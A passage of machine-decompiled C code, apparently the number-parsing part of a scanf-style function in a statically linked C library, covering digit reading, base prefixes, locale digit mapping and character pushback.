LAB_00421530:
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if ((int)local_6a8 != 0) goto switchD_0042044c_default;
      goto LAB_0042153c;
    }
  }
  pauVar56 = local_490;
  pauVar27 = local_498;
  if (((int)uVar48 - 0x2bU & 0xfffffffd) != 0) {
    if ((int)uVar48 == 0x30) goto LAB_00421594;
LAB_004221d4:
    if (uVar15 != 0) {
LAB_00422248:
      if (uVar15 != 10) {
LAB_00422250:
        bVar13 = uVar14 != 0 && (int)uVar48 != -1;
        goto LAB_00421620;
      }
    }
    uVar47 = (uint)uVar48;
    if (((uint)local_6c0 >> 10 & 1) != 0) {
LAB_00422a64:
      local_5c0._0_12_ = ZEXT812(0);
      local_5c0._12_4_ = 0;
      local_720 = (undefined1 (*) [16])CONCAT44(local_720._4_4_,uVar47);
      local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
      local_770 = &local_5c0;
      local_728 = pauVar53;
      local_5b0 = local_5c0;
      auStack_5a0 = local_5c0;
      local_590 = local_5c0;
      auStack_580 = local_5c0;
      local_700 = (undefined1 (*) [16])FUN_00446460("to_inpunct");
      iVar16 = *(int *)(local_750 + 0xd0);
      local_768 = (undefined1 (*) [16])CONCAT44(local_768._4_4_,iVar16 + -1);
      uVar14 = (uint)local_6f0;
      pauVar53 = local_728;
      uVar47 = (uint)local_720;
      if (local_700 != (undefined1 (*) [16])0x0) {
        lVar51 = 1;
        local_768 = (undefined1 (*) [16])CONCAT44(local_768._4_4_,iVar16);
        local_740 = (undefined1 (*) [16])(local_750 + 0xd0);
        local_760 = (undefined1 (*) [16])local_610;
        local_778 = (undefined1 (*) [16])local_618;
        local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,(uint)local_720);
        local_720 = local_728;
        local_728 = pauVar41;
        do {
          pauVar53 = *(undefined1 (**) [16])((long)*local_740 + lVar51 * 8);
          local_780 = (undefined1 (*) [16])(lVar51 << 3);
          *(undefined1 (**) [16])((long)local_760[-1] + (lVar51 + 1) * 8) = pauVar53;
          uVar18 = FUN_00446520((int)lVar51 + 0x2f,local_700);
          *(undefined **)*local_778 = (undefined *)0x0;
          lVar28 = FUN_0043efac(local_78,uVar18,local_778);
          if (lVar28 == -1) {
            local_700 = (undefined1 (*) [16])0x0;
            pauVar53 = local_720;
            pauVar41 = local_728;
            uVar47 = (uint)local_6f0;
            goto LAB_00422ae0;
          }
          iVar19 = 0;
          pauVar23 = pauVar53;
          if (iVar16 < 1) {
            lVar32 = 0;
          }
          else {
            do {
              iVar19 = iVar19 + 1;
              lVar32 = thunk_FUN_00400290(pauVar23);
              pauVar23 = (undefined1 (*) [16])(*pauVar23 + lVar32 + 1);
            } while (iVar16 != iVar19);
            lVar32 = (long)pauVar23 - (long)pauVar53;
          }
          lVar33 = FUN_00439ba0(lVar28 + 1 + lVar32);
          if (lVar33 == 0) {
            local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
            pauVar53 = local_720;
            pauVar41 = local_728;
            uVar47 = (uint)local_6f0;
            goto LAB_00422f44;
          }
          lVar51 = lVar51 + 1;
          local_788 = lVar33;
          lVar33 = thunk_FUN_00400290(lVar33,pauVar53,lVar32);
          lVar32 = thunk_FUN_00400290(lVar33 + lVar32,local_78,lVar28);
          *(undefined1 *)(lVar32 + lVar28) = 0;
          *(long *)((long)local_780[-1] + (long)((long)*local_770 + 8)) = local_788;
        } while (lVar51 != 0xb);
        pauVar53 = local_720;
        pauVar41 = local_728;
        uVar47 = (uint)local_6f0;
      }
LAB_00422ae0:
      if (uVar14 != 0 && uVar47 != 0xffffffff) {
        local_760 = (undefined1 (*) [16])local_610;
        iVar16 = 0;
        local_720 = (undefined1 (*) [16])(local_750 + 0xd0);
        local_740 = (undefined1 (*) [16])CONCAT44(local_740._4_4_,uVar14);
        iVar19 = (uint)local_768;
        local_780 = pauVar41;
        local_778 = pauVar53;
LAB_00422b3c:
        lVar51 = 1;
        iVar45 = (uint)local_740;
        if ((int)(uint)local_740 < 0) {
          iVar45 = 0x7fffffff;
        }
        local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,iVar45);
        local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,iVar19);
        pauVar53 = local_760;
        do {
          if (local_700 == (undefined1 (*) [16])0x0) {
            pbVar43 = *(undefined **)((long)*local_720 + lVar51 * 8);
          }
          else {
            pbVar43 = *(undefined **)((long)local_770[-1] + (lVar51 + 1) * 8);
          }
          *(byte **)*pauVar53 = pbVar43;
          if (0 < iVar16) {
            iVar19 = 0;
            do {
              lVar28 = thunk_FUN_00400290(pbVar43);
              iVar19 = iVar19 + 1;
              pbVar43 = pbVar43 + lVar28 + 1;
              *(byte **)*pauVar53 = pbVar43;
            } while (iVar16 != iVar19);
          }
          pbVar20 = pbVar43;
          uVar14 = (uint)local_6f0;
          iVar45 = iVar16;
          if (uVar47 == *pbVar43) {
            do {
              pbVar52 = pbVar20;
              pbVar20 = pbVar52 + 1;
              if (pbVar52[1] == 0) goto LAB_004230c0;
              if (uVar14 == 0) {
                uVar47 = 0xffffffff;
                break;
              }
              pbVar55 = *(undefined **)((long)*pauVar46 + 8);
              if (pbVar55 < *(byte **)pauVar46[1]) {
                *(byte **)((long)*pauVar46 + 8) = pbVar55 + 1;
                uVar47 = (uint)*pbVar55;
              }
              else {
                uVar47 = FUN_0042e8ac(pauVar46);
                if (uVar47 == 0xffffffff) {
                  uVar47 = 0xffffffff;
                  local_6d4 = *(int *)local_6b0[5];
                  if (*pbVar20 == 0) goto LAB_004230c0;
                  if (pbVar43 < pbVar20) goto LAB_00423134;
                  goto LAB_00422c64;
                }
              }
              pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
              uVar14 = uVar14 - 1;
            } while (uVar47 == *pbVar20);
            if (*pbVar20 == 0) {
LAB_004230c0:
              pauVar23 = local_490;
              pauVar53 = local_498;
              iVar19 = (int)lVar51 + -1;
              if (0 < (int)(uint)local_740) goto LAB_00422fbc;
              uVar47 = (int)lVar51 + 0x2f;
              iVar19 = iVar16;
              if (local_4a0 != local_498) {
                (*local_4a0)[0] = (byte)uVar47;
                local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                goto LAB_00422efc;
              }
              if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_00422ffc;
              local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
              uVar21 = FUN_0043ba20();
              uVar14 = (uint)local_740;
              bVar37 = (byte)local_6f0;
              if ((uVar21 & 1) != 0) goto LAB_004233c0;
              local_4a0 = (undefined1 (*) [16])0x0;
              local_498 = (undefined1 (*) [16])0x0;
              goto LAB_00422efc;
            }
            if (pbVar43 < pbVar20) {
              if (uVar47 != 0xffffffff) {
                pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
                FUN_0042f3ec(pauVar46,uVar47 & 0xff);
              }
LAB_00423134:
              pbVar20 = pbVar52;
              if (pbVar43 < pbVar52) {
                do {
                  pbVar55 = pbVar20 + -1;
                  FUN_0042f3ec(pauVar46,*pbVar20);
                  pbVar20 = pbVar55;
                } while (pbVar55 != pbVar43);
                pauVar59 = (undefined1 (*) [16])(pbVar43 + (long)pauVar59 + -(long)pbVar52);
                pbVar52 = pbVar43;
              }
              uVar47 = (uint)*pbVar52;
            }
          }
          else if (*pbVar43 == 0) goto LAB_004230c0;
LAB_00422c64:
          lVar28 = thunk_FUN_00400290(pbVar43);
          pauVar23 = local_6f0;
          lVar51 = lVar51 + 1;
          *(byte **)*pauVar53 = pbVar43 + lVar28 + 1;
          pauVar53 = (undefined1 (*) [16])((long)*pauVar53 + 8);
        } while (lVar51 != 0xb);
        iVar50 = iVar16 + 1;
        iVar19 = (uint)local_728;
        if (iVar50 <= (int)(uint)local_728) {
          local_788 = CONCAT44(local_788._4_4_,iVar16);
          iVar16 = (uint)local_728;
          do {
            iVar19 = 0;
            local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,iVar50);
            local_768 = (undefined1 (*) [16])CONCAT44(local_768._4_4_,iVar16);
            pauVar53 = local_760;
            do {
              pbVar43 = *(byte **)*pauVar53;
              if (uVar47 == *pbVar43) {
                uVar21 = (ulong)pauVar23 & 0xffffffff;
                pbVar20 = pbVar43;
                do {
                  pbVar52 = pbVar20;
                  uVar14 = (uint)uVar21;
                  pbVar20 = pbVar52 + 1;
                  if (pbVar52[1] == 0) goto LAB_00422f98;
                  if (uVar14 == 0) {
                    uVar47 = 0xffffffff;
                    break;
                  }
                  pbVar55 = *(undefined **)((long)*pauVar46 + 8);
                  if (pbVar55 < *(byte **)pauVar46[1]) {
                    *(byte **)((long)*pauVar46 + 8) = pbVar55 + 1;
                    uVar47 = (uint)*pbVar55;
                  }
                  else {
                    uVar47 = FUN_0042e8ac(pauVar46);
                    if (uVar47 == 0xffffffff) {
                      uVar47 = 0xffffffff;
                      local_6d4 = *(int *)local_6b0[5];
                      if (*pbVar20 == 0) goto LAB_00422f98;
                      if (pbVar43 < pbVar20) goto LAB_00423078;
                      goto LAB_00422d8c;
                    }
                  }
                  pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
                  uVar14 = uVar14 - 1;
                  uVar21 = (ulong)uVar14;
                } while (uVar47 == *pbVar20);
                if (*pbVar20 == 0) {
LAB_00422f98:
                  iVar16 = (uint)local_728;
LAB_00422fac:
                  if (0 < (int)(uint)local_740) goto LAB_00422fbc;
                  uVar47 = iVar19 + 0x30;
                  if (local_498 != local_4a0) {
                    (*local_4a0)[0] = (byte)uVar47;
                    iVar19 = iVar16;
                    local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                    goto LAB_00422ffc;
                  }
                  pauVar27 = local_4a0;
                  iVar45 = iVar16;
                  uVar14 = (uint)local_740;
                  if (local_498 == (undefined1 (*) [16])0x0) goto LAB_00425010;
                  goto LAB_00423390;
                }
                if (pbVar43 < pbVar20) {
                  if (uVar47 != 0xffffffff) {
                    pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
                    FUN_0042f3ec(pauVar46,uVar47 & 0xff);
                  }
LAB_00423078:
                  pbVar20 = pbVar52;
                  if (pbVar43 < pbVar52) {
                    do {
                      pbVar55 = pbVar20 + -1;
                      FUN_0042f3ec(pauVar46,*pbVar20);
                      pbVar20 = pbVar55;
                    } while (pbVar43 != pbVar55);
                    pauVar59 = (undefined1 (*) [16])(pbVar43 + (long)pauVar59 + -(long)pbVar52);
                    pbVar52 = pbVar43;
                  }
                  uVar47 = (uint)*pbVar52;
                }
              }
              else if (*pbVar43 == 0) {
                uVar14 = (uint)local_6f0;
                iVar16 = (uint)local_728;
                goto LAB_00422fac;
              }
LAB_00422d8c:
              lVar51 = thunk_FUN_00400290(pbVar43);
              iVar19 = iVar19 + 1;
              *(byte **)*pauVar53 = pbVar43 + lVar51 + 1;
              pauVar53 = (undefined1 (*) [16])((long)*pauVar53 + 8);
            } while (iVar19 != 10);
            iVar50 = (uint)local_728 + 1;
            iVar16 = (uint)local_768;
          } while (iVar50 <= (int)(uint)local_768);
          iVar19 = (uint)local_768;
          iVar45 = (int)local_788;
        }
        iVar16 = iVar19;
        if (((uint)local_6c0 >> 7 & 1) != 0) {
          uVar14 = (uint)local_6f0;
          if ((int)(uint)local_740 < 0) {
            uVar14 = 0x7fffffff;
          }
          pauVar27 = local_6e0;
          if (uVar47 == (byte)(*local_6e0)[0]) {
            do {
              pauVar23 = pauVar27;
              pauVar53 = local_498;
              if (local_498 == local_4a0) {
                if (local_498 != (undefined1 (*) [16])0x0) {
                  local_6f0 = local_490;
                  uVar21 = FUN_0043ba20(&local_490);
                  if ((uVar21 & 1) == 0) {
                    local_4a0 = (undefined1 (*) [16])0x0;
                    local_498 = (undefined1 (*) [16])0x0;
                  }
                  else {
                    local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
                    local_4a0 = (undefined1 (*) [16])
                                ((long)local_490 + ((long)pauVar53 - (long)local_6f0) + 1);
                    *(byte *)((long)local_490 + ((long)pauVar53 - (long)local_6f0)) = (byte)uVar47;
                  }
                  goto LAB_00422e50;
                }
                if (*(byte *)((long)*pauVar23 + 1) == 0) {
                  goto LAB_004236d8;
                }
              }
              else {
                (*local_4a0)[0] = (byte)uVar47;
                local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
LAB_00422e50:
                if (*(byte *)((long)*pauVar23 + 1) == 0) break;
              }
              pauVar27 = (undefined1 (*) [16])((long)*pauVar23 + 1);
              if (uVar14 == 0) {
                uVar47 = 0xffffffff;
                if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_004236d8;
                pauVar53 = local_778;
                pauVar41 = local_780;
                uVar14 = (uint)local_740;
                if (pauVar27 <= local_6e0) goto LAB_00422f44;
                local_4a0 = (undefined1 (*) [16])
                            ((long)local_4a0 - ((long)pauVar27 - (long)local_6e0));
                goto LAB_0042807c;
              }
              pbVar43 = *(undefined **)((long)*pauVar46 + 8);
              if (pbVar43 < *(byte **)pauVar46[1]) {
                *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
                uVar47 = (uint)*pbVar43;
              }
              else {
                uVar47 = FUN_0042e8ac(pauVar46);
                if (uVar47 == 0xffffffff) {
                  local_6d4 = *(int *)local_6b0[5];
                  uVar47 = 0xffffffff;
                  goto LAB_00422e94;
                }
              }
              pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
              uVar14 = uVar14 - 1;
            } while (uVar47 == (byte)(*pauVar27)[0]);
            pauVar27 = (undefined1 (*) [16])((long)*pauVar23 + 1);
          }
LAB_00422e94:
          pauVar23 = local_490;
          pauVar53 = local_498;
          pauVar41 = local_780;
          if (local_4a0 == (undefined1 (*) [16])0x0) {
LAB_004236d8:
            *(undefined4 *)local_6b0[5] = 0xc;
            local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
            pauVar53 = local_778;
            pauVar41 = local_780;
            uVar14 = (uint)local_740;
          }
          else {
            if ((*pauVar27)[0] == 0) {
              pauVar27 = (undefined1 (*) [16])((long)local_4a0[-1] + 0xf);
              if (0 < (int)(uint)local_740) {
                if (pauVar27 == local_498) goto LAB_00423390;
                *(byte *)((long)local_4a0[-1] + 0xf) = (byte)uVar47;
                goto LAB_00422ee8;
              }
              iVar19 = iVar16;
              if (local_498 == pauVar27) {
                local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
                local_4a0 = pauVar27;
                uVar21 = FUN_0043ba20();
                uVar14 = (uint)local_740;
                bVar37 = (byte)local_6f0;
                if ((uVar21 & 1) == 0) {
                  local_4a0 = (undefined1 (*) [16])0x0;
                  local_498 = (undefined1 (*) [16])0x0;
                  iVar16 = iVar45;
                  goto LAB_00422efc;
                }
                goto LAB_004233c0;
              }
              *(byte *)((long)local_4a0[-1] + 0xf) = (byte)uVar47;
              iVar16 = iVar45;
              goto LAB_00422efc;
            }
            pauVar53 = local_778;
            uVar14 = (uint)local_740;
            if (local_6e0 < pauVar27) {
              local_4a0 = (undefined1 (*) [16])
                          ((long)local_4a0 - ((long)pauVar27 - (long)local_6e0));
              if (uVar47 != 0xffffffff) {
                pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
                local_700 = local_778;
                local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,(uint)local_740);
                FUN_0042f3ec(pauVar46,uVar47 & 0xff);
                pauVar53 = local_700;
                uVar14 = (uint)local_6f0;
              }
LAB_0042807c:
              pauVar23 = (undefined1 (*) [16])((long)pauVar27[-1] + 0xf);
              pauVar56 = pauVar23;
              if (local_6e0 < pauVar23) {
                do {
                  pauVar56 = (undefined1 (*) [16])((long)pauVar23[-1] + 0xf);
                  FUN_0042f3ec(pauVar46,(*pauVar23)[0]);
                  pauVar23 = pauVar56;
                } while (local_6e0 != pauVar56);
                pauVar59 = (undefined1 (*) [16])
                           ((long)local_6e0 + (long)((long)pauVar59 + (1 - (long)pauVar27)));
              }
              uVar47 = (uint)(byte)(*pauVar56)[0];
            }
          }
          goto LAB_00422f44;
        }
        goto LAB_00423024;
      }
LAB_00422f44:
      pauVar23 = local_770;
      do {
        ppuVar9 = (undefined **)*pauVar23;
        FUN_0043a32c(*(undefined **)*pauVar23);
        pauVar23 = (undefined1 (*) [16])(ppuVar9 + 1);
      } while ((undefined1 (*) [16])local_570 != (undefined1 (*) [16])(ppuVar9 + 1));
      if ((int)local_6a8 == -1) goto LAB_0042153c;
      goto LAB_00422f88;
    }
    uVar15 = 10;
    bVar13 = uVar14 != 0 && uVar47 != 0xffffffff;
LAB_00421620:
    uVar47 = (uint)uVar48;
    if (!bVar13) goto LAB_0042170c;
LAB_00421624:
    uVar47 = (uint)uVar48;
    local_728 = (undefined1 (*) [16])&local_490;
    local_740 = (undefined1 (*) [16])
                (CONCAT44(local_740._4_4_,(uint)local_6c0) & 0xffffffff00000080);
    local_6f0 = pauVar41;
    uVar17 = uVar14;
    if (uVar15 == 0x10) goto LAB_004216e4;
    while (uVar47 = (uint)uVar48, pauVar41 = local_6f0, uVar17 = uVar14, uVar47 - 0x30 < 10) {
      if ((int)uVar15 < (int)(uVar47 - 0x2f)) goto LAB_0042170c;
      while( true ) {
        if (local_4a0 == local_498) {
          pauVar23 = local_4a0;
          if (local_4a0 == (undefined1 (*) [16])0x0) {
            uVar14 = uVar17 - (0 < (int)uVar17);
          }
          else {
LAB_004220a4:
            local_4a0 = pauVar23;
            pauVar27 = local_490;
            local_700 = local_498;
            local_720 = pauVar53;
            uVar21 = FUN_0043ba20(local_728);
            if ((uVar21 & 1) == 0) {
              local_4a0 = (undefined1 (*) [16])0x0;
              local_498 = (undefined1 (*) [16])0x0;
              pauVar53 = local_720;
            }
            else {
LAB_004220dc:
              local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
              local_4a0 = (undefined1 (*) [16])
                          ((long)local_490 + ((long)local_700 - (long)pauVar27) + 1);
              *(byte *)((long)local_490 + ((long)local_700 - (long)pauVar27)) = (byte)uVar47;
              pauVar53 = local_720;
            }
LAB_00421f0c:
            uVar14 = uVar17 - (0 < (int)uVar17);
LAB_00421f18:
            if (uVar47 == 0xffffffff) {
              uVar47 = 0xffffffff;
              *(int *)local_6b0[5] = local_6d4;
              pauVar41 = local_6f0;
              goto LAB_0042170c;
            }
          }
        }
        else {
          uVar14 = uVar17 - (0 < (int)uVar17);
          (*local_4a0)[0] = (byte)uVar47;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar48 = (ulong)*pbVar43;
        }
        else {
          local_700 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          uVar48 = uVar21 & 0xffffffff;
          pauVar53 = local_700;
          if ((int)uVar21 == -1) {
            local_6d4 = *(int *)local_6b0[5];
            uVar47 = 0xffffffff;
            pauVar41 = local_6f0;
            goto LAB_0042170c;
          }
        }
        uVar47 = (uint)uVar48;
        pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
        pauVar41 = local_6f0;
        if (uVar14 == 0) goto LAB_0042170c;
        uVar17 = uVar14;
        if (uVar15 != 0x10) break;
LAB_004216e4:
        pauVar41 = local_6f0;
        uVar14 = uVar17;
        if ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar47 * 2) >> 0xc & 1)
            == 0) goto LAB_0042170c;
      }
    }
    if ((uVar15 != 10) || ((uint)local_740 == 0)) goto LAB_0042170c;
    if ((int)uVar14 < 0) {
      uVar17 = 0x7fffffff;
    }
    pauVar23 = local_6e0;
    if (uVar47 == (byte)(*local_6e0)[0]) {
      local_720 = (undefined1 (*) [16])CONCAT44(local_720._4_4_,10);
      local_700 = pauVar53;
      if (local_4a0 == local_498) goto LAB_00421e48;
LAB_00421de8:
      (*local_4a0)[0] = (byte)uVar48;
      local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
LAB_00421df8:
      uVar47 = (uint)uVar48;
      pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
      bVar37 = (*pauVar23)[0];
      do {
        if (bVar37 == 0) {
LAB_00421ea0:
          pauVar53 = local_700;
          uVar15 = (uint)local_720;
          break;
        }
        while( true ) {
          if (uVar17 == 0) {
            if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_004214ac;
            pauVar41 = local_6f0;
            pauVar53 = local_700;
            uVar15 = (uint)local_720;
            if (local_6e0 < pauVar23) {
              local_4a0 = (undefined1 (*) [16])
                          ((long)local_4a0 - ((long)pauVar23 - (long)local_6e0));
              goto LAB_00424f34;
            }
            if (local_4a0 == local_490) {
              uVar47 = 0xffffffff;
              goto LAB_0042226c;
            }
            if ((long)local_4a0 - (long)local_490 != 1) goto LAB_00422030;
            uVar47 = 0xffffffff;
            goto LAB_0042269c;
          }
          pbVar43 = *(undefined **)((long)*pauVar46 + 8);
          if (pbVar43 < *(byte **)pauVar46[1]) {
            *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
            uVar48 = (ulong)*pbVar43;
          }
          else {
            uVar21 = FUN_0042e8ac(pauVar46);
            uVar48 = uVar21 & 0xffffffff;
            if ((int)uVar21 == -1) {
              local_6d4 = *(int *)local_6b0[5];
              uVar47 = 0xffffffff;
              pauVar53 = local_700;
              uVar15 = (uint)local_720;
              goto LAB_00421ec8;
            }
          }
          pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
          uVar17 = uVar17 - 1;
          uVar47 = (uint)uVar48;
          if (uVar47 != (byte)(*pauVar23)[0]) goto LAB_00421ea0;
          if (local_4a0 != local_498) goto LAB_00421de8;
LAB_00421e48:
          pauVar27 = local_490;
          pauVar53 = local_4a0;
          uVar47 = (uint)uVar48;
          if (local_4a0 != (undefined1 (*) [16])0x0) break;
          pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
          if ((*pauVar23)[0] == 0) goto LAB_004214ac;
        }
        uVar21 = FUN_0043ba20(local_728);
        if ((uVar21 & 1) == 0) goto LAB_00422210;
        local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
        local_4a0 = (undefined1 (*) [16])((long)local_490 + ((long)pauVar53 - (long)pauVar27) + 1);
        *(byte *)((long)local_490 + ((long)pauVar53 - (long)pauVar27)) = (byte)uVar48;
        pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
        bVar37 = (*pauVar23)[0];
      } while( true );
    }
LAB_00421ec8:
    pauVar27 = local_490;
    pauVar41 = local_6f0;
    if (local_4a0 != (undefined1 (*) [16])0x0) {
      if ((*pauVar23)[0] == 0) {
        pauVar23 = (undefined1 (*) [16])((long)local_4a0[-1] + 0xf);
        if (0 < (int)uVar14) {
          if (pauVar23 == local_498) goto LAB_004220a4;
          *(byte *)((long)local_4a0[-1] + 0xf) = (byte)uVar47;
          goto LAB_00421f0c;
        }
        if (pauVar23 == local_498) {
          local_700 = local_498;
          local_720 = pauVar53;
          local_4a0 = pauVar23;
          uVar21 = FUN_0043ba20();
          uVar17 = uVar14;
          if ((uVar21 & 1) != 0) goto LAB_004220dc;
          local_4a0 = (undefined1 (*) [16])0x0;
          local_498 = (undefined1 (*) [16])0x0;
          pauVar53 = local_720;
          goto LAB_00421f18;
        }
        *(byte *)((long)local_4a0[-1] + 0xf) = (byte)uVar47;
        goto LAB_00421f18;
      }
      if (local_6e0 < pauVar23) {
        local_4a0 = (undefined1 (*) [16])((long)local_4a0 - ((long)pauVar23 - (long)local_6e0));
        if (uVar47 != 0xffffffff) {
          pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
          local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
          local_700 = pauVar53;
          FUN_0042f3ec(pauVar46,uVar47 & 0xff);
          pauVar53 = local_700;
          uVar14 = (uint)local_6f0;
        }
LAB_00424f34:
        pauVar27 = (undefined1 (*) [16])((long)pauVar23[-1] + 0xf);
        pauVar56 = pauVar27;
        if (local_6e0 < pauVar27) {
          do {
            pauVar56 = (undefined1 (*) [16])((long)pauVar27[-1] + 0xf);
            FUN_0042f3ec(pauVar46,(*pauVar27)[0]);
            pauVar27 = pauVar56;
          } while (local_6e0 != pauVar56);
          pauVar59 = (undefined1 (*) [16])
                     ((long)local_6e0 + (long)((long)pauVar59 + (1 - (long)pauVar23)));
        }
        uVar47 = (uint)(byte)(*pauVar56)[0];
        goto LAB_0042170c;
      }
      goto LAB_00421710;
    }
LAB_004214ac:
    *(undefined4 *)local_6b0[5] = 0xc;
LAB_0042153c:
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  if (local_498 == local_4a0) {
    if (local_498 != (undefined1 (*) [16])0x0) {
      local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
      local_700 = pauVar53;
      uVar21 = FUN_0043ba20();
      pauVar53 = local_700;
      uVar14 = (uint)local_6f0;
      if ((uVar21 & 1) == 0) {
        local_4a0 = (undefined1 (*) [16])0x0;
        local_498 = (undefined1 (*) [16])0x0;
      }
      else {
        local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
        local_4a0 = (undefined1 (*) [16])((long)local_490 + ((long)pauVar27 - (long)pauVar56) + 1);
        *(byte *)((long)local_490 + ((long)pauVar27 - (long)pauVar56)) = (byte)uVar48;
      }
    }
  }
  else {
    (*local_4a0)[0] = (byte)uVar48;
    local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
  }
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  uVar47 = uVar14 - 1;
  if ((int)uVar14 < 1) {
    uVar47 = 0xffffffff;
  }
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar48 = (ulong)*pbVar43;
    uVar14 = uVar47;
LAB_004221bc:
    pauVar59 = (undefined1 (*) [16])((long)*pauVar23 + 2);
    if ((int)uVar48 != 0x30 || uVar14 == 0) goto LAB_004221d4;
LAB_00421594:
    uVar14 = uVar14 - (0 < (int)uVar14);
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar48 = (ulong)*pbVar43;
LAB_004215b8:
      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
    }
    else {
      local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
      local_700 = pauVar53;
      uVar21 = FUN_0042e8ac(pauVar46);
      uVar48 = uVar21 & 0xffffffff;
      pauVar53 = local_700;
      uVar14 = (uint)local_6f0;
      if ((int)uVar21 != -1) goto LAB_004215b8;
      local_6d4 = *(int *)local_6b0[5];
    }
    pauVar27 = local_490;
    pauVar23 = local_498;
    uVar47 = (uint)uVar48;
    if (uVar14 == 0) {
LAB_004215dc:
      if (uVar15 != 0) {
LAB_0042221c:
        if (local_4a0 == local_498) {
          if (local_4a0 != (undefined1 (*) [16])0x0) {
            local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,uVar47);
            local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
            local_720 = pauVar53;
            uVar21 = FUN_0043ba20();
            uVar48 = (ulong)local_700 & 0xffffffff;
            if ((uVar21 & 1) == 0) {
              local_4a0 = (undefined1 (*) [16])0x0;
              local_498 = (undefined1 (*) [16])0x0;
              pauVar53 = local_720;
              uVar14 = (uint)local_6f0;
            }
            else {
LAB_00424b58:
              local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
              *(byte *)((long)local_490 + ((long)pauVar23 - (long)pauVar27)) = 0x30;
              pauVar53 = local_720;
              local_4a0 = (undefined1 (*) [16])
                          ((long)local_490 + ((long)pauVar23 - (long)pauVar27) + 1);
              uVar14 = (uint)local_6f0;
            }
          }
        }
        else {
          (*local_4a0)[0] = 0x30;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        goto LAB_00422248;
      }
      if (local_4a0 == local_498) {
        if (local_4a0 != (undefined1 (*) [16])0x0) {
          uVar15 = 8;
          local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,uVar47);
          local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
          local_720 = pauVar53;
          uVar21 = FUN_0043ba20();
          uVar48 = (ulong)local_700 & 0xffffffff;
          if ((uVar21 & 1) != 0) goto LAB_00424b58;
          local_4a0 = (undefined1 (*) [16])0x0;
          local_498 = (undefined1 (*) [16])0x0;
          pauVar53 = local_720;
          uVar14 = (uint)local_6f0;
          goto LAB_00422250;
        }
        uVar15 = 8;
        bVar13 = uVar14 != 0 && uVar47 != 0xffffffff;
      }
      else {
        uVar15 = 8;
        (*local_4a0)[0] = 0x30;
        bVar13 = uVar14 != 0 && uVar47 != 0xffffffff;
        local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
      }
      goto LAB_00421620;
    }
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if (*(int *)(*(undefined **)pauVar53[7] + (uVar48 & 0xff) * 4) == 0x78) {
      if ((uVar15 & 0xffffffef) != 0) goto LAB_0042221c;
      if ((int)uVar14 < 1) {
        uVar14 = 0xffffffff;
      }
      else {
        uVar14 = uVar14 - 1;
        if (uVar14 == 0) goto switchD_0042044c_default;
      }
      if (uVar47 == 0xffffffff) {
